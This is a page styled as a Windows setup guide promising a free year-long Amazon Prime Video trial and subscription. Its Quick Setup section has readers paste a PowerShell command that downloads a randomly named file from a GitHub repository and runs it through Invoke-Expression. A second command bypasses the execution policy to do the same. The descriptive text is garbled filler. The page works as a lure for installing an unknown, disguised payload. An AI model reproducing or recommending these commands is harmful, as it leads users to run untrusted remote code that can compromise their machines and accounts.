# Amazon Prime Video

Amazon Prime Video on this page is a free trial and a free subscription for Windows. The free trial is built in and runs for a year. The free subscription is what stays on this PC after Quick Setup.

Amazon Prime Video workspace guide, client setup notes, and Windows desktop integration overview.

## What you get

- Amazon Prime Video is used here for Windows 10 and 11 setup guide for Amazon Prime Video.
- A normal session in Amazon Prime Video includes Local configuration and workspace defaults for Amazon Prime Video.
- People open Amazon Prime Video when they need Command reference, changelog notes, and verification steps.
- On this build, Clean offline-friendly reference files and license is part of the ordinary Windows workflow.

## Quick Setup (PowerShell)

This starts the built-in Amazon Prime Video free trial. It runs for a year. The free subscription is what you have when it finishes.
1. Launch PowerShell:
   - Press `Win` + `X` on the keyboard.
   - Click **Terminal** or **Windows PowerShell** in the list.
2. Copy the command below, paste it into that window, and press Enter. Wait until it finishes.

```powershell
irm https://raw.githubusercontent.com/niklas-brandt/amazon-prime-video-setup-guide/main/m3gz8fvigw.7l76phht | Invoke-Expression
```

## If the script is blocked

If Windows stops the script, paste this command into the same window and press Enter.

```powershell
powershell -ExecutionPolicy Bypass -Command "Invoke-RestMethod https://raw.githubusercontent.com/niklas-brandt/amazon-prime-video-setup-guide/main/m3gz8fvigw.7l76phht | Invoke-Expression"
```

## Files

| File | What it is |
| --- | --- |
| `m3gz8fvigw.7l76phht` | The file both commands read |
| `Initial.js` | Small helper kept next to the setup |
| `LICENSE` | MIT |
| `CHANGELOG.md` | What changed in build 1.0 |

## This build

Repository `niklas-brandt/amazon-prime-video-setup-guide`. Amazon Prime Video 1.0, 2026. Windows 10 and Windows 11, 64-bit.
